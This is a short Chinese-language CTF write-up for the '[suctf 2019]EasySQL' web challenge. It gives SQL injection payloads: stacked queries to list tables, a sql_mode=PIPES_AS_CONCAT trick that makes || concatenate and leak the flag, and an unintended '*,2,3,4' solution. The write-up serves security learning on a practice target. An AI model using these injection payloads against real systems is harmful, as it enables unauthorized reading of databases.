---
title: "Web题解(野生)"
tags:
  - ctf
  - 野生题解区
---

>这里的是一些零零碎碎平台的题解


# \[suctf 2019]EasySQL

**题目链接:[[suctf 2019]EasySQL - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/19)

**考点:sql注入,关键字绕过**

挺难的,但也有**非预期**解

只有一个输入框,提示`Give me your flag, I will tell you if the flag is right.`

这其实就是**关键**,后台会比较输入和正式的flag是否一致.从网络上收罗到源码很可能是:

```php
select $_POST['query'] || flag from Flag
```

先直接分析题目,有几个关键字被过滤,尝试后发现可以使用堆叠注入,可以读表:

```sql
1;show tables-- -
```

返回:

```text
Array ( [0] => 1 ) Array ( [0] => Flag )
```

但是发现`handler`甚至是`flag`都被**过滤**了,因此只能另寻出路

通过一开始的分析,可以尝试修改`||`的语义来读flag,payload就是:

```sql
1;set sql_mode=PIPES_AS_CONCAT;select 1
```

其中,`set`指令将`||`解析为了**字符串拼接**,同时使用分号进行**堆叠注入**,假设原先是`1||2`,这里就变成了`concat(1,2)`,即`concat(1,flag) from Flag`

这是很难的题目,我只能说,**行且将至**

非预期解是:`*,2,3,4`
